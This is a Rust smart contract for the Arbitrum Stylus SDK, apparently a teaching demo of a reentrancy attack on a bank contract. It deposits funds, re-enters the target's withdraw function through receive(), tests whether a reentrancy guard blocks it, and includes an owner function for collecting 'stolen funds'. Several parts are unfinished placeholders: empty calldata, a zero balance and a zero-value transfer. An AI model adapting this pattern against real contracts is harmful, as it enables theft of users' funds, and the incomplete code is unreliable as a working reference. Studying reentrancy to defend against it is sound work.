use stylus_sdk::{
    alloy_primitives::{Address, U256},
    call::Call,
    msg,
    storage::{StorageAddress, StorageU256},
    stylus_proc::{entrypoint, external, storage, SolidityError},
    ArbResult,
};

/// Malicious contract that attempts reentrancy attacks
/// This demonstrates how the attack would work and why protection is needed
#[storage]
#[entrypoint]
pub struct AttackerContract {
    /// Target bank contract address
    target: StorageAddress,
    
    /// Attack counter to prevent infinite recursion in demo
    attack_count: StorageU256,
    
    /// Maximum attack attempts
    max_attacks: StorageU256,
    
    /// Owner of the attacker contract
    owner: StorageAddress,
}

/// Custom error for attack failure
#[derive(SolidityError)]
pub enum AttackError {
    #[solidify(name = "AttackFailed", args(reason: String))]
    AttackFailed { reason: String },
    
    #[solidify(name = "NotOwner", args())]
    NotOwner {},
    
    #[solidify(name = "InsufficientBalance", args())]
    InsufficientBalance {},
}

impl AttackerContract {
    /// Initialize the attacker contract
    pub fn init(&mut self, target_address: Address) -> ArbResult<()> {
        self.target.set(target_address);
        self.attack_count.set(U256::ZERO);
        self.max_attacks.set(U256::from(3)); // Limit attacks to prevent gas exhaustion
        self.owner.set(msg::sender());
        Ok(())
    }

    /// Only owner modifier
    fn only_owner(&self) -> ArbResult<()> {
        if msg::sender() != self.owner.get() {
            return Err(AttackError::NotOwner {}.into());
        }
        Ok(())
    }
}

#[external]
impl AttackerContract {
    /// Step 1: Deposit some ETH into the target contract
    #[payable]
    pub fn setup_attack(&mut self) -> ArbResult<()> {
        self.only_owner()?;
        
        let target_addr = self.target.get();
        let deposit_amount = msg::value();
        
        if deposit_amount == U256::ZERO {
            return Err(AttackError::InsufficientBalance {}.into());
        }

        // Call deposit function on target contract
        let deposit_call = Call::new()
            .value(deposit_amount);

        // Encode the deposit() function call
        // Function signature: deposit() -> 0xd0e30db0
        let deposit_data = [0xd0, 0xe3, 0x0d, 0xb0];
        
        match deposit_call.call(target_addr, &deposit_data) {
            Ok(_) => Ok(()),
            Err(_) => Err(AttackError::AttackFailed { 
                reason: "Failed to deposit".to_string() 
            }.into()),
        }
    }

    /// Step 2: Launch reentrancy attack against vulnerable withdraw function
    pub fn attack_vulnerable(&mut self) -> ArbResult<()> {
        self.only_owner()?;
        
        let target_addr = self.target.get();
        
        // Reset attack counter
        self.attack_count.set(U256::ZERO);

        // Call withdraw_vulnerable() function
        // Function signature: withdraw_vulnerable() -> needs to be calculated
        let withdraw_call = Call::new();
        
        // This would trigger the reentrancy through the receive() function
        match withdraw_call.call(target_addr, &[]) {
            Ok(_) => Ok(()),
            Err(_) => Err(AttackError::AttackFailed { 
                reason: "Reentrancy attack failed".to_string() 
            }.into()),
        }
    }

    /// Step 3: Try to attack the protected function (should fail)
    pub fn attack_protected(&mut self) -> ArbResult<()> {
        self.only_owner()?;
        
        let target_addr = self.target.get();
        
        // Reset attack counter
        self.attack_count.set(U256::ZERO);

        // Call withdraw_safe() function
        let withdraw_call = Call::new();
        
        // This should be blocked by the reentrancy guard
        match withdraw_call.call(target_addr, &[]) {
            Ok(_) => Err(AttackError::AttackFailed { 
                reason: "Protected function should have reverted".to_string() 
            }.into()),
            Err(_) => Ok(()), // Expected to fail due to reentrancy protection
        }
    }

    /// Receive function - this is called during ETH transfer and enables reentrancy
    #[payable]
    pub fn receive(&mut self) -> ArbResult<()> {
        let current_count = self.attack_count.get();
        let max_attacks = self.max_attacks.get();
        
        // Limit the number of reentrant calls to prevent gas exhaustion
        if current_count < max_attacks {
            self.attack_count.set(current_count + U256::from(1));
            
            // Try to call withdraw again (this is the reentrancy)
            let target_addr = self.target.get();
            let withdraw_call = Call::new();
            
            // Attempt another withdrawal
            let _ = withdraw_call.call(target_addr, &[]);
        }
        
        Ok(())
    }

    /// Fallback function - alternative entry point for reentrancy
    pub fn fallback(&mut self) -> ArbResult<()> {
        self.receive()
    }

    /// Get attack statistics
    pub fn get_attack_count(&self) -> U256 {
        self.attack_count.get()
    }

    /// Get target address
    pub fn get_target(&self) -> Address {
        self.target.get()
    }

    /// Get contract balance
    pub fn get_balance(&self) -> U256 {
        // This would need to be implemented to check the contract's ETH balance
        U256::ZERO
    }

    /// Withdraw any stolen funds (only owner)
    pub fn withdraw_profits(&mut self) -> ArbResult<()> {
        self.only_owner()?;
        
        let owner_addr = self.owner.get();
        
        // In a real implementation, you'd check the contract's balance
        // and transfer it to the owner
        let withdraw_call = Call::new()
            .value(U256::ZERO); // Would use actual balance
            
        match withdraw_call.call(owner_addr, &[]) {
            Ok(_) => Ok(()),
            Err(_) => Err(AttackError::AttackFailed { 
                reason: "Failed to withdraw profits".to_string() 
            }.into()),
        }
    }

    /// Emergency function to update target (only owner)
    pub fn set_target(&mut self, new_target: Address) -> ArbResult<()> {
        self.only_owner()?;
        self.target.set(new_target);
        Ok(())
    }

    /// Set maximum attack attempts (only owner)
    pub fn set_max_attacks(&mut self, max: U256) -> ArbResult<()> {
        self.only_owner()?;
        self.max_attacks.set(max);
        Ok(())
    }
}